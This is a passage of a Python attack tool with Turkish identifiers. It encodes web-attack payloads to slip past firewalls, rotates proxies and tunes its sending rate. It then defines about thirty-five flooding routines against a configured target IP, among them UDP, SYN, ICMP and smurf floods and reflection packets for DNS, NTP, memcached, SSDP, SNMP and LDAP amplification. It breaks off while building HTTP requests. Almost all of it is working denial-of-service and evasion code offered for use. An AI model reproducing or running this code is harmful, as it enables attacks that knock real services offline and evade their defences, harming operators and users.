        return headers

    @staticmethod
    def encode_payload(payload, enc):
        if enc == "url":
            return quote(payload, safe="")
        elif enc == "double_url":
            return quote(quote(payload, safe=""), safe="")
        elif enc == "hex":
            return "".join(f"\\x{ord(c):02x}" for c in payload)
        elif enc == "unicode":
            return "".join(f"\\u{ord(c):04x}" for c in payload)
        elif enc == "base64":
            return base64.b64encode(payload.encode()).decode()
        elif enc == "html":
            return "".join(f"&#{ord(c)};" for c in payload)
        elif enc == "utf7":
            return "".join(f"+{ord(c):04X}" if ord(c) > 127 else c for c in payload)
        elif enc == "mixed":
            out = ""
            for c in payload:
                r = random.random()
                if r < 0.3:
                    out += f"\\x{ord(c):02x}"
                elif r < 0.5:
                    out += quote(c, safe="")
                elif r < 0.7:
                    out += c.upper() if random.random() < 0.5 else c.lower()
                else:
                    out += c
            return out
        return payload

    @staticmethod
    def case_switch(payload):
        return "".join(c.upper() if random.random() < 0.5 else c.lower() for c in payload)

    @staticmethod
    def random_comment(payload):
        return re.sub(r"\s+", f"/**/", payload)

    @staticmethod
    def rastgele_payload(tip="sqli"):
        if tip == "sqli":
            p = random.choice(WAFBypass.SQLI_PAYLOADS)
        elif tip == "xss":
            p = random.choice(WAFBypass.XSS_PAYLOADS)
        elif tip == "lfi":
            p = random.choice(WAFBypass.LFI_PAYLOADS)
        elif tip == "rce":
            p = random.choice(WAFBypass.RCE_PAYLOADS)
        elif tip == "ssrf":
            p = random.choice(WAFBypass.SSRF_PAYLOADS)
        elif tip == "xxe":
            p = random.choice(WAFBypass.XXE_PAYLOADS)
        else:
            p = rs(20)
        enc = random.choice(WAFBypass.ENCODINGS)
        return WAFBypass.encode_payload(p, enc)

    @staticmethod
    def rastgele_path():
        if not Config.RANDOM_PATH:
            return random.choice(["/", "/index.html", "/api"])
        paths = [
            "/", "/index.html", "/api", "/login", "/admin",
            "/" + rs(8), "/" + rs(8) + ".html", "/" + rs(8) + ".php",
            "/api/" + rs(8), "/user/" + rs(8), "/admin/" + rs(8),
        ]
        return random.choice(paths)


# ============================================================
# PROXY HAVUZU
# ============================================================
class ProxyPool:
    def __init__(self):
        self.proxies = []
        self.lock = RLock()
        self.idx = 0
        self.basarili = []
        self.basarisiz = []

    def ekle(self, proxy):
        with self.lock:
            if proxy not in self.proxies:
                self.proxies.append(proxy)

    def yukle(self, path):
        try:
            with open(path) as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        self.ekle(line)
            return len(self.proxies)
        except Exception:
            return 0

    def al(self):
        with self.lock:
            if not self.proxies:
                return None
            p = self.proxies[self.idx % len(self.proxies)]
            self.idx += 1
            return p

    def test_et(self, proxy, url="http://httpbin.org/ip", timeout=5):
        try:
            proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
            r = requests.get(url, proxies=proxies, timeout=timeout, verify=False)
            return r.status_code == 200
        except:
            return False


proxy_pool = ProxyPool()


# ============================================================
# ADAPTIVE RATE CONTROLLER
# ============================================================
class AdaptiveRate:
    def __init__(self):
        self.limit = 1000
        self.min_limit = 10
        self.max_limit = Config.MAX_RATE
        self.basarisiz_oran = 0.0
        self.lock = RLock()
        self.delay = 0.0
        self.history = deque(maxlen=100)

    def guncelle(self, basarili, gecen):
        with self.lock:
            self.history.append((basarili, gecen))
            if len(self.history) < 10:
                return
            basari_oran = sum(1 for b, _ in self.history if b) / len(self.history)
            if basari_oran > 0.9:
                self.limit = min(self.max_limit, self.limit * 1.05 + 10)
            elif basari_oran < 0.5:
                self.limit = max(self.min_limit, self.limit * 0.85 - 5)
            self.delay = 1.0 / max(self.limit, 1) if self.limit > 0 else 0

    def bekle(self):
        if self.delay > 0:
            time.sleep(self.delay)


rate_ctl = AdaptiveRate()


# ============================================================
# HTTP/2 DESTEK
# ============================================================
def h2_baglanti(host, port, use_ssl=True, timeout=5):
    if not H2_OK:
        return None
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect((host, port))
        if use_ssl:
            ctx = TLSRandomizer.context_olustur()
            sock = ctx.wrap_socket(sock, server_hostname=host)
        config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        conn = h2.connection.H2Connection(config=config)
        conn.initiate_connection()
        sock.sendall(conn.data_to_send())
        return sock, conn
    except Exception:
        return None


def h2_istek(sock, conn, method, path, headers):
    try:
        stream_id = conn.get_next_available_stream_id()
        conn.send_headers(stream_id, [
            (":method", method),
            (":path", path),
            (":scheme", "https"),
            (":authority", headers.get("Host", "")),
        ] + [(k.lower(), v) for k, v in headers.items() if k.lower() != "host"])
        conn.end_stream(stream_id)
        sock.sendall(conn.data_to_send())
        return True
    except:
        return False


# ============================================================
# LIVE LOG (CLI)
# ============================================================
class LiveLog:
    def __init__(self):
        self.lines = deque(maxlen=100)
        self.lock = RLock()
        self.callback = None
        self.print_lock = Lock()

    def ekle(self, msg, tip="info"):
        with self.lock:
            self.lines.append((dt.now().strftime("%H:%M:%S"), tip, msg))
            if self.callback:
                try:
                    self.callback(msg, tip)
                except:
                    pass
        # CLI'a renkli yazdır
        renkler = {
            "info": R.CYAN,
            "ok": R.YESIL,
            "err": R.KIRMIZI,
            "warn": R.SARI,
            "attack": R.MOR,
        }
        renk = renkler.get(tip, R.BEYAZ)
        with self.print_lock:
            print(f"{R.GRI}[{dt.now().strftime('%H:%M:%S')}]{R.SIFIRLA} {renk}{msg}{R.SIFIRLA}")

    def tumu(self):
        with self.lock:
            return list(self.lines)

    def temizle(self):
        with self.lock:
            self.lines.clear()

live_log = LiveLog()


# ============================================================
# SAVE/LOAD CONFIG
# ============================================================
def config_kaydet(path="config.json"):
    data = {
        "thread": Config.THREAD,
        "sure": Config.SURE,
        "paket_boyut": Config.PAKET_BOYUT,
        "waf_bypass": Config.WAF_BYPASS,
        "waf_level": Config.WAF_LEVEL,
        "adaptive": Config.ADAPTIVE,
        "tls_fingerprint": Config.TLS_FINGERPRINT,
        "sayfa_kesif": Config.SAYFA_KESIF,
        "port_kesif": Config.PORT_KESIF,
        "subdomain_kesif": Config.SUBDOMAIN_KESIF,
        "live_log": Config.LIVE_LOG,
        "max_veri_mb": Config.MAX_VERI_MB,
        "max_toplam_paket": Config.MAX_TOPLAM_PAKET,
        "sure_limit": Config.SURE_LIMIT,
        "rapor_json": Config.RAPOR_JSON,
        "rapor_html": Config.RAPOR_HTML,
        "rapor_txt": Config.RAPOR_TXT,
        "rapor_csv": Config.RAPOR_CSV,
    }
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        return True
    except:
        return False


def config_yukle(path="config.json"):
    try:
        with open(path) as f:
            data = json.load(f)
        Config.THREAD = data.get("thread", Config.THREAD)
        Config.SURE = data.get("sure", Config.SURE)
        Config.PAKET_BOYUT = data.get("paket_boyut", Config.PAKET_BOYUT)
        Config.WAF_BYPASS = data.get("waf_bypass", Config.WAF_BYPASS)
        Config.WAF_LEVEL = data.get("waf_level", Config.WAF_LEVEL)
        Config.ADAPTIVE = data.get("adaptive", Config.ADAPTIVE)
        Config.TLS_FINGERPRINT = data.get("tls_fingerprint", Config.TLS_FINGERPRINT)
        Config.SAYFA_KESIF = data.get("sayfa_kesif", Config.SAYFA_KESIF)
        Config.PORT_KESIF = data.get("port_kesif", Config.PORT_KESIF)
        Config.SUBDOMAIN_KESIF = data.get("subdomain_kesif", Config.SUBDOMAIN_KESIF)
        Config.LIVE_LOG = data.get("live_log", Config.LIVE_LOG)
        Config.MAX_VERI_MB = data.get("max_veri_mb", Config.MAX_VERI_MB)
        Config.MAX_TOPLAM_PAKET = data.get("max_toplam_paket", Config.MAX_TOPLAM_PAKET)
        Config.SURE_LIMIT = data.get("sure_limit", Config.SURE_LIMIT)
        Config.RAPOR_JSON = data.get("rapor_json", Config.RAPOR_JSON)
        Config.RAPOR_HTML = data.get("rapor_html", Config.RAPOR_HTML)
        Config.RAPOR_TXT = data.get("rapor_txt", Config.RAPOR_TXT)
        Config.RAPOR_CSV = data.get("rapor_csv", Config.RAPOR_CSV)
        return True
    except:
        return False


# ============================================================
# LOG YARDIMCILARI
# ============================================================
def log_info(msg):
    live_log.ekle(msg, "info")

def log_ok(msg):
    live_log.ekle(f"✓ {msg}", "ok")

def log_err(msg):
    live_log.ekle(f"✗ {msg}", "err")

def log_warn(msg):
    live_log.ekle(f"⚠ {msg}", "warn")

def log_attack(msg):
    live_log.ekle(f"⚔ {msg}", "attack")


# ============================================================
# BÖLÜM 3: LAYER 3/4 SALDIRILARI (AYNEN)
# ============================================================
def saldiri_udp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8388608)
        sock.setblocking(False)
        while not Config.DURDUR:
            try:
                boyut = random.choice([Config.PAKET_BOYUT, 1472, 8192, 65507])
                pkt = rb(boyut)
                sock.sendto(pkt, (Config.HEDEF_IP, rport()))
                stats.ekle(True, len(pkt), "UDP-FLOOD")
            except BlockingIOError:
                time.sleep(0.001)
            except:
                stats.ekle(False, 0, "UDP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_udp_jumbo(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 16777216)
        while not Config.DURDUR:
            try:
                pkt = rb(65507)
                sock.sendto(pkt, (Config.HEDEF_IP, rport()))
                stats.ekle(True, len(pkt), "UDP-JUMBO")
            except:
                stats.ekle(False, 0, "UDP-JUMBO", hata="conn")
        sock.close()
    except:
        pass


def saldiri_syn(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.close()
            stats.ekle(True, 40, "TCP-SYN", "port")
        except:
            stats.ekle(False, 0, "TCP-SYN", hata="conn")


def saldiri_connect(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((Config.HEDEF_IP, rport()))
            data = rb(Config.PAKET_BOYUT)
            s.sendall(data)
            s.close()
            stats.ekle(True, len(data), "TCP-CONNECT", "port")
        except:
            stats.ekle(False, 0, "TCP-CONNECT", hata="conn")


def saldiri_ack(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.send(b'\x00' * random.randint(64, 1024))
            s.close()
            stats.ekle(True, 512, "TCP-ACK", "port")
        except:
            stats.ekle(False, 0, "TCP-ACK", hata="conn")


def saldiri_rst(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
            s.close()
            stats.ekle(True, 40, "TCP-RST", "port")
        except:
            stats.ekle(False, 0, "TCP-RST", hata="conn")


def saldiri_null(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.send(b'\x00' * Config.PAKET_BOYUT)
            s.close()
            stats.ekle(True, Config.PAKET_BOYUT, "NULL-BYTE", "port")
        except:
            stats.ekle(False, 0, "NULL-BYTE", hata="conn")


def saldiri_xmas(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.send(b'\xff\xff\xff\xff' * (Config.PAKET_BOYUT // 4))
            s.close()
            stats.ekle(True, Config.PAKET_BOYUT, "TCP-XMAS", "port")
        except:
            stats.ekle(False, 0, "TCP-XMAS", hata="conn")


def saldiri_fin(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.close()
            stats.ekle(True, 40, "TCP-FIN", "port")
        except:
            stats.ekle(False, 0, "TCP-FIN", hata="conn")


def saldiri_icmp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        while not Config.DURDUR:
            try:
                pkt = b'\x08\x00\x00\x00' + rb(Config.PAKET_BOYUT - 4)
                sock.sendto(pkt, (Config.HEDEF_IP, 0))
                stats.ekle(True, len(pkt), "ICMP-FLOOD")
            except PermissionError:
                break
            except:
                stats.ekle(False, 0, "ICMP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_smurf(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        while not Config.DURDUR:
            try:
                pkt = b'\x08\x00\x00\x00' + rb(1472)
                sock.sendto(pkt, (Config.HEDEF_IP, 0))
                stats.ekle(True, len(pkt), "ICMP-SMURF")
            except:
                stats.ekle(False, 0, "ICMP-SMURF", hata="conn")
        sock.close()
    except:
        pass


def saldiri_frag(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                for _ in range(random.randint(10, 50)):
                    pkt = rb(random.randint(64, 1500))
                    sock.sendto(pkt, (Config.HEDEF_IP, rport()))
                    stats.ekle(True, len(pkt), "FRAGMENTATION")
            except:
                stats.ekle(False, 0, "FRAGMENTATION", hata="conn")
        sock.close()
    except:
        pass


def saldiri_amp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                dns = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\x01\x00\x01'
                sock.sendto(dns, (Config.HEDEF_IP, 53))
                stats.ekle(True, len(dns), "AMPLIFICATION")
                ntp = b'\x17\x00\x03\x2a' + b'\x00' * 44
                sock.sendto(ntp, (Config.HEDEF_IP, 123))
                stats.ekle(True, len(ntp), "AMPLIFICATION")
                ssdp = b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n'
                sock.sendto(ssdp, (Config.HEDEF_IP, 1900))
                stats.ekle(True, len(ssdp), "AMPLIFICATION")
                memcached = b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'
                sock.sendto(memcached, (Config.HEDEF_IP, 11211))
                stats.ekle(True, len(memcached), "AMPLIFICATION")
                snmp = bytes.fromhex("302602010104067075626c6963a019020400000000020100020100300b300906052b060102010500")
                sock.sendto(snmp, (Config.HEDEF_IP, 161))
                stats.ekle(True, len(snmp), "AMPLIFICATION")
                ldap = bytes.fromhex("300c020101600702010304000000")
                sock.sendto(ldap, (Config.HEDEF_IP, 389))
                stats.ekle(True, len(ldap), "AMPLIFICATION")
                coap = bytes.fromhex("400101bb")
                sock.sendto(coap, (Config.HEDEF_IP, 5683))
                stats.ekle(True, len(coap), "AMPLIFICATION")
                mdns = b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x05_http\x04_tcp\x05local\x00\x00\x0c\x00\x01'
                sock.sendto(mdns, (Config.HEDEF_IP, 5353))
                stats.ekle(True, len(mdns), "AMPLIFICATION")
            except:
                stats.ekle(False, 0, "AMPLIFICATION", hata="conn")
        sock.close()
    except:
        pass


def saldiri_dns_query(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                qname = ".".join(rs(5) for _ in range(3))
                pkt = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00'
                for part in qname.split("."):
                    pkt += bytes([len(part)]) + part.encode()
                pkt += b'\x00\x00\x01\x00\x01'
                sock.sendto(pkt, (Config.HEDEF_IP, 53))
                stats.ekle(True, len(pkt), "DNS-QUERY", "dns")
            except:
                stats.ekle(False, 0, "DNS-QUERY", hata="conn")
        sock.close()
    except:
        pass


def saldiri_dns_rand(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                parts = [rs(random.randint(3, 12)) for _ in range(random.randint(2, 5))]
                qname = ".".join(parts) + ".com"
                pkt = os.urandom(2) + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00'
                for p in qname.split("."):
                    pkt += bytes([len(p)]) + p.encode()
                pkt += b'\x00\x00\xff\x00\x01'
                sock.sendto(pkt, (Config.HEDEF_IP, 53))
                stats.ekle(True, len(pkt), "DNS-RAND", "dns")
            except:
                stats.ekle(False, 0, "DNS-RAND", hata="conn")
        sock.close()
    except:
        pass


def saldiri_ntp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'\x17\x00\x03\x2a' + b'\x00' * 44
                sock.sendto(pkt, (Config.HEDEF_IP, 123))
                stats.ekle(True, len(pkt), "NTP-FLOOD")
            except:
                stats.ekle(False, 0, "NTP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_memcached(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'
                sock.sendto(pkt, (Config.HEDEF_IP, 11211))
                stats.ekle(True, len(pkt), "MEMCACHED")
            except:
                stats.ekle(False, 0, "MEMCACHED", hata="conn")
        sock.close()
    except:
        pass


def saldiri_ssdp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n'
                sock.sendto(pkt, (Config.HEDEF_IP, 1900))
                stats.ekle(True, len(pkt), "SSDP-FLOOD")
            except:
                stats.ekle(False, 0, "SSDP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_ldap(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = bytes.fromhex("300c020101600702010304000000")
                sock.sendto(pkt, (Config.HEDEF_IP, 389))
                stats.ekle(True, len(pkt), "LDAP-FLOOD")
            except:
                stats.ekle(False, 0, "LDAP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_snmp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = bytes.fromhex("302602010104067075626c6963a019020400000000020100020100300b300906052b060102010500")
                sock.sendto(pkt, (Config.HEDEF_IP, 161))
                stats.ekle(True, len(pkt), "SNMP-FLOOD")
            except:
                stats.ekle(False, 0, "SNMP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_quic(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = bytes.fromhex("c000000001088394c8f03e5157080000449e00000002")
                pkt += rb(random.randint(100, 1200))
                sock.sendto(pkt, (Config.HEDEF_IP, Config.HEDEF_PORT or 443))
                stats.ekle(True, len(pkt), "QUIC-FLOOD")
            except:
                stats.ekle(False, 0, "QUIC-FLOOD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_portscan(thread_id):
    while not Config.DURDUR:
        try:
            port = random.randint(1, 65535)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            result = s.connect_ex((Config.HEDEF_IP, port))
            if result == 0:
                data = rb(random.randint(64, 4096))
                s.send(data)
                stats.ekle(True, len(data), "PORT-SCAN", "port")
            else:
                stats.ekle(True, 40, "PORT-SCAN", "port")
            s.close()
        except:
            stats.ekle(False, 0, "PORT-SCAN", hata="conn")


def saldiri_udp_rand(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                port = random.randint(1, 65535)
                pkt = rb(random.randint(64, 1472))
                sock.sendto(pkt, (Config.HEDEF_IP, port))
                stats.ekle(True, len(pkt), "UDP-RAND")
            except:
                stats.ekle(False, 0, "UDP-RAND", hata="conn")
        sock.close()
    except:
        pass


def saldiri_half_open(thread_id):
    socks = []
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            s.connect_ex((Config.HEDEF_IP, rport()))
            socks.append(s)
            stats.ekle(True, 40, "TCP-HALF-OPEN", "port")
            if len(socks) > 1000:
                for old in socks[:500]:
                    try: old.close()
                    except: pass
                socks = socks[500:]
        except:
            stats.ekle(False, 0, "TCP-HALF-OPEN", hata="conn")


def saldiri_pause(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.send(b'\x00' * 100)
            time.sleep(0.05)
            s.close()
            stats.ekle(True, 100, "TCP-PAUSE", "port")
        except:
            stats.ekle(False, 0, "TCP-PAUSE", hata="conn")


def saldiri_dns_null(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x01'
                sock.sendto(pkt, (Config.HEDEF_IP, 53))
                stats.ekle(True, len(pkt), "DNS-NULL")
            except:
                stats.ekle(False, 0, "DNS-NULL", hata="conn")
        sock.close()
    except:
        pass


def saldiri_chargen(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'\x01' + rb(1024)
                sock.sendto(pkt, (Config.HEDEF_IP, 19))
                stats.ekle(True, len(pkt), "CHARGEN")
            except:
                stats.ekle(False, 0, "CHARGEN", hata="conn")
        sock.close()
    except:
        pass


def saldiri_qotd(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                pkt = b'\x01' + rb(512)
                sock.sendto(pkt, (Config.HEDEF_IP, 17))
                stats.ekle(True, len(pkt), "QOTD")
            except:
                stats.ekle(False, 0, "QOTD", hata="conn")
        sock.close()
    except:
        pass


def saldiri_udp_frag_rand(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not Config.DURDUR:
            try:
                for _ in range(random.randint(5, 30)):
                    pkt = rb(random.randint(8, 2000))
                    sock.sendto(pkt, (Config.HEDEF_IP, rport()))
                    stats.ekle(True, len(pkt), "UDP-FRAG-RAND")
            except:
                stats.ekle(False, 0, "UDP-FRAG-RAND", hata="conn")
        sock.close()
    except:
        pass


def saldiri_keepalive(thread_id):
    socks = []
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect_ex((Config.HEDEF_IP, rport()))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            try:
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPIDLE, 1)
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPINTVL, 1)
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPCNT, 5)
            except:
                pass
            socks.append(s)
            stats.ekle(True, 40, "TCP-KEEPALIVE", "port")
            if len(socks) > 500:
                for old in socks[:250]:
                    try: old.close()
                    except: pass
                socks = socks[250:]
            time.sleep(0.01)
        except:
            stats.ekle(False, 0, "TCP-KEEPALIVE", hata="conn")


def saldiri_udp_bw(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 33554432)
        while not Config.DURDUR:
            try:
                for _ in range(10):
                    pkt = rb(65507)
                    sock.sendto(pkt, (Config.HEDEF_IP, rport()))
                    stats.ekle(True, len(pkt), "UDP-BW")
            except:
                stats.ekle(False, 0, "UDP-BW", hata="conn")
        sock.close()
    except:
        pass


def saldiri_multiconnect(thread_id):
    while not Config.DURDUR:
        try:
            sockets = []
            for _ in range(random.randint(5, 20)):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.1)
                    s.connect_ex((Config.HEDEF_IP, rport()))
                    sockets.append(s)
                except:
                    pass
            stats.ekle(True, len(sockets) * 40, "TCP-MULTI", "port")
            time.sleep(0.05)
            for s in sockets:
                try: s.close()
                except: pass
        except:
            stats.ekle(False, 0, "TCP-MULTI", hata="conn")


def saldiri_amp_multi(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        amp_payloads = [
            (53, b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\x01\x00\x01'),
            (123, b'\x17\x00\x03\x2a' + b'\x00' * 44),
            (1900, b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n'),
            (11211, b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'),
            (161, bytes.fromhex("302602010104067075626c6963a019020400000000020100020100300b300906052b060102010500")),
            (389, bytes.fromhex("300c020101600702010304000000")),
        ]
        while not Config.DURDUR:
            try:
                port, pkt = random.choice(amp_payloads)
                sock.sendto(pkt, (Config.HEDEF_IP, port))
                stats.ekle(True, len(pkt), "AMP-MULTI")
            except:
                stats.ekle(False, 0, "AMP-MULTI", hata="conn")
        sock.close()
    except:
        pass


def saldiri_urgent(thread_id):
    while not Config.DURDUR:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.1)
            s.connect_ex((Config.HEDEF_IP, rport()))
            try:
                s.send(b'\x00' * 1024, socket.MSG_OOB)
            except:
                pass
            s.close()
            stats.ekle(True, 1024, "TCP-URGENT", "port")
        except:
            stats.ekle(False, 0, "TCP-URGENT", hata="conn")


def saldiri_igmp(thread_id):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_IGMP)
        while not Config.DURDUR:
            try:
                pkt = bytes.fromhex("2200fefd00000000") + rb(8)
                sock.sendto(pkt, (Config.HEDEF_IP, 0))
                stats.ekle(True, len(pkt), "IGMP-FLOOD")
            except:
                stats.ekle(False, 0, "IGMP-FLOOD", hata="conn")
        sock.close()
    except:
        pass


LAYER34_SALDIRILAR = [
    ("UDP-FLOOD", saldiri_udp),
    ("UDP-JUMBO", saldiri_udp_jumbo),
    ("UDP-RAND", saldiri_udp_rand),
    ("UDP-BW", saldiri_udp_bw),
    ("UDP-FRAG-RAND", saldiri_udp_frag_rand),
    ("TCP-SYN", saldiri_syn),
    ("TCP-CONNECT", saldiri_connect),
    ("TCP-ACK", saldiri_ack),
    ("TCP-RST", saldiri_rst),
    ("TCP-FIN", saldiri_fin),
    ("TCP-XMAS", saldiri_xmas),
    ("TCP-NULL", saldiri_null),
    ("TCP-HALF-OPEN", saldiri_half_open),
    ("TCP-PAUSE", saldiri_pause),
    ("TCP-KEEPALIVE", saldiri_keepalive),
    ("TCP-MULTI", saldiri_multiconnect),
    ("TCP-URGENT", saldiri_urgent),
    ("ICMP-FLOOD", saldiri_icmp),
    ("ICMP-SMURF", saldiri_smurf),
    ("IGMP-FLOOD", saldiri_igmp),
    ("FRAGMENTATION", saldiri_frag),
    ("AMPLIFICATION", saldiri_amp),
    ("AMP-MULTI", saldiri_amp_multi),
    ("DNS-QUERY", saldiri_dns_query),
    ("DNS-RAND", saldiri_dns_rand),
    ("DNS-NULL", saldiri_dns_null),
    ("NTP-FLOOD", saldiri_ntp),
    ("MEMCACHED", saldiri_memcached),
    ("SSDP-FLOOD", saldiri_ssdp),
    ("LDAP-FLOOD", saldiri_ldap),
    ("SNMP-FLOOD", saldiri_snmp),
    ("CHARGEN", saldiri_chargen),
    ("QOTD", saldiri_qotd),
    ("QUIC-FLOOD", saldiri_quic),
    ("PORT-SCAN", saldiri_portscan),
]


# ============================================================
# BÖLÜM 4: LAYER 7 SALDIRILARI (AYNEN)
# ============================================================
def http_baglanti(host, port, use_ssl=None, timeout=0.5, sni=None):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if use_ssl is None:
            use_ssl = Config.USE_SSL or port == 443
        if use_ssl:
            if Config.TLS_FINGERPRINT:
                ctx = TLSRandomizer.context_olustur()
            else:
                ctx = ssl._create_unverified_context()
            try:
                s = ctx.wrap_socket(s, server_hostname=sni or host)
            except:
                pass
        return s
    except:
        return None


def http_headers(host, extra=None, method="GET", body_len=0):
    if Config.WAF_BYPASS:
        headers = WAFBypass.bypass_headers()
    else:
        headers = {
            "User-Agent": Config.USER_AGENT,
            "Accept": "*/*",
            "Connection": "close",
        }
    headers["Host"] = host
    if body_len > 0:
        headers["Content-Length"] = str(body_len)
    if extra:
        headers.update(extra)
    return headers


def http_istek_olustur(method, path, headers, body=None):
    hdr_str = "".join(f"{k}: {v}\r\n" for k, v in headers.items())
    req = f"{method} {path} HTTP/1.1\r\n{hdr_str}\r\n"
    if body:
        return req.encode() + body
    return req.encode()


